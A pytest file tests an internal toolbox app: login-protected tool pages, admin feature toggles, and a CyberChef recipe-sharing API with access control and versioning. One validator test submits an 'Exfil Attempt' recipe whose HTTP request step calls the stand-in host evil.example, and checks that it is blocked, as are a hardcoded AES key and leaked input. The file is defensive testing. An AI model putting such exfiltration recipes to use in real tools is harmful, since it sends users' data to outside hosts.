"""Backend unit & integration tests for SSO static protection, tool_registry, and CyberChef Recipe Publish."""
from __future__ import annotations

import secrets
import sys
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "tool-box-ad"))


@pytest.fixture()
def client(tmp_path: Path, monkeypatch):
    db_file = tmp_path / "test_toolbox.sqlite"
    monkeypatch.setenv("TOOLBOX_SQLITE_PATH", str(db_file))
    monkeypatch.setenv("TOOLBOX_DEV_AUTH", "1")
    monkeypatch.setenv("TOOLBOX_AUTH_SECRET", secrets.token_hex(32))
    monkeypatch.setenv("PAIRDROP_ASSERTION_SECRET", secrets.token_hex(32))

    from core import db
    from app import create_app

    db._initialized_paths.clear()
    application = create_app()
    return TestClient(application)


def login_as(client: TestClient, user_id: str) -> dict:
    resp = client.post("/api/auth/dev-login", json={"user_id": user_id})
    assert resp.status_code == 200
    return resp.json()["user"]


def test_missing_secrets_fail_fast(monkeypatch):
    monkeypatch.delenv("TOOLBOX_AUTH_SECRET", raising=False)
    monkeypatch.delenv("PAIRDROP_ASSERTION_SECRET", raising=False)
    from core.auth_dev import validate_required_secrets

    with pytest.raises(RuntimeError):
        validate_required_secrets()


def test_unauthenticated_static_and_api_access_blocked(client: TestClient):
    assert client.get("/tool-integrations/pdf-write/index.html").status_code == 401
    assert client.get("/tool-integrations/cyberchef/index.html").status_code == 401
    assert client.get("/api/recipes").status_code == 401
    assert client.get("/api/tools").status_code == 401
    assert client.get("/pairdrop/config").status_code == 401
    assert client.get("/api/auth/verify").status_code == 401


def test_authenticated_static_assets_and_feature_flag_rollback(client: TestClient):
    login_as(client, "user1")
    tools_resp = client.get("/api/tools")
    assert tools_resp.status_code == 200
    tools_body = tools_resp.json()
    assert tools_body["success"] is True
    tool_ids = [t["tool_id"] for t in tools_body["data"]["tools"]]
    primary = ["pdf-write", "cyberchef", "floating-drop"]
    for masking in ("image-masking", "text-masking"):
        expected = [*primary, masking]
        assert [tool for tool in tool_ids if tool in expected] == expected
    cats = {t["tool_id"]: t["category"] for t in tools_body["data"]["tools"]}
    assert {tool: cats[tool] for tool in (*primary, "image-masking", "text-masking")} == {
        "pdf-write": "utility", "cyberchef": "encoding", "floating-drop": "utility",
        "image-masking": "security", "text-masking": "security",
    }

    r_pdf = client.get("/tool-integrations/pdf-write/index.html")
    assert r_pdf.status_code == 200
    assert "no-store" in r_pdf.headers.get("cache-control", "")
    assert r_pdf.headers.get("x-frame-options") == "SAMEORIGIN"

    r_cc = client.get("/tool-integrations/cyberchef/index.html")
    assert r_cc.status_code == 200
    assert "cyberchef-toolbox-bridge.js" in r_cc.text

    # Non-admin cannot toggle feature flags (PUT preferred over PATCH)
    assert client.put("/api/tools/pdf-write/toggle", json={"status": "inactive"}).status_code == 403

    # Admin can independently disable and re-enable a tool (rollback test)
    login_as(client, "admin")
    off_resp = client.put("/api/tools/pdf-write/toggle", json={"status": "inactive"})
    assert off_resp.status_code == 200
    assert off_resp.json()["success"] is True
    assert off_resp.json()["data"]["status"] == "inactive"
    assert client.get("/tool-integrations/pdf-write/index.html").status_code == 503
    assert client.get("/tool-integrations/cyberchef/index.html").status_code == 200

    on_resp = client.put("/api/tools/pdf-write/toggle", json={"status": "active"})
    assert on_resp.status_code == 200
    assert on_resp.json()["data"]["status"] == "active"
    assert client.get("/tool-integrations/pdf-write/index.html").status_code == 200


def test_recipe_publish_blocks_inputs_secrets_and_dangerous_ops(client: TestClient):
    login_as(client, "user1")

    # 1) Raw input field included -> blocked
    r_input = client.post(
        "/api/recipes",
        json={
            "title": "Bad Input Included",
            "input": "secret customer log",
            "recipe_json": [{"op": "From Base64", "args": ["A-Za-z0-9+/=", True, False]}],
        },
    )
    assert r_input.status_code == 400
    assert "input" in r_input.json()["detail"]

    # 2) CyberChef deep-link `input=` leaked in description -> blocked
    r_url = client.post(
        "/api/recipes",
        json={
            "title": "URL Leak",
            "description": "https://gchq.github.io/CyberChef/#recipe=From_Base64()&input=c2VjcmV0",
            "recipe_json": [{"op": "From Base64", "args": ["A-Za-z0-9+/=", True, False]}],
        },
    )
    assert r_url.status_code == 400

    # 3) External HTTP request operation -> blocked
    r_http = client.post(
        "/api/recipes",
        json={
            "title": "Exfil Attempt",
            "recipe_json": [
                {"op": "HTTP request", "args": ["GET", "https://evil.example", "", "Cross-Origin Resource Sharing", False]}
            ],
        },
    )
    assert r_http.status_code == 400

    # 4) Hardcoded AES key -> blocked
    r_aes = client.post(
        "/api/recipes",
        json={
            "title": "Hardcoded AES Key",
            "recipe_json": [
                {
                    "op": "AES Decrypt",
                    "args": [
                        {"option": "Hex", "string": "00112233445566778899aabbccddeeff"},
                        {"option": "Hex", "string": ""},
                        "CBC",
                        "Hex",
                        "Raw",
                    ],
                }
            ],
        },
    )
    assert r_aes.status_code == 400


def test_recipe_publish_acl_and_versioning_roundtrip(client: TestClient):
    # Author user1 publishes From Base64 -> Gunzip -> JSON Beautify
    login_as(client, "user1")
    created = client.post(
        "/api/recipes",
        json={
            "title": "Gzip Base64 JSON 디코더",
            "category": "Log & Payload",
            "description": "압축된 Base64 JSON 응답을 복원합니다.",
            "status": "published",
            "visibility": "authenticated",
            "recipe_json": [
                {"op": "From Base64", "args": ["A-Za-z0-9+/=", True, False]},
                {"op": "Gunzip", "args": []},
                {"op": "JSON Beautify", "args": ["  ", False, False]},
            ],
        },
    )
    assert created.status_code == 201
    created_body = created.json()
    assert created_body["success"] is True
    rec = created_body["data"]
    rec_id = rec["id"]
    assert rec["version"] == 1
    assert rec["step_count"] == 3

    # Colleague user2 can view & run, but cannot update or delete
    login_as(client, "user2")
    fetched = client.get(f"/api/recipes/{rec_id}")
    assert fetched.status_code == 200
    assert fetched.json()["success"] is True
    assert fetched.json()["data"]["title"] == "Gzip Base64 JSON 디코더"
    assert client.delete(f"/api/recipes/{rec_id}").status_code == 403

    # Author user1 updates recipe -> version increments to v2, while ?v=1 stays pinned
    login_as(client, "user1")
    updated = client.put(
        f"/api/recipes/{rec_id}",
        json={
            "title": "Gzip Base64 JSON 디코더 (정렬 강화)",
            "change_note": "키 정렬 활성화",
            "recipe_json": [
                {"op": "From Base64", "args": ["A-Za-z0-9+/=", True, False]},
                {"op": "JSON Beautify", "args": ["    ", True, False]},
            ],
        },
    )
    assert updated.status_code == 200
    assert updated.json()["success"] is True
    assert updated.json()["data"]["version"] == 2

    login_as(client, "user2")
    latest = client.get(f"/api/recipes/{rec_id}").json()["data"]
    pinned_v1 = client.get(f"/api/recipes/{rec_id}?v=1").json()["data"]
    assert latest["version"] == 2
    assert latest["step_count"] == 2
    assert pinned_v1["version"] == 1
    assert pinned_v1["step_count"] == 3

    # Private owner-only recipe is invisible to user2
    login_as(client, "user1")
    priv = client.post(
        "/api/recipes",
        json={
            "title": "개인 초안 레시피",
            "status": "draft",
            "visibility": "owner",
            "recipe_json": [{"op": "To Hex", "args": ["Space", 0]}],
        },
    ).json()["data"]
    login_as(client, "user2")
    assert client.get(f"/api/recipes/{priv['id']}").status_code == 403
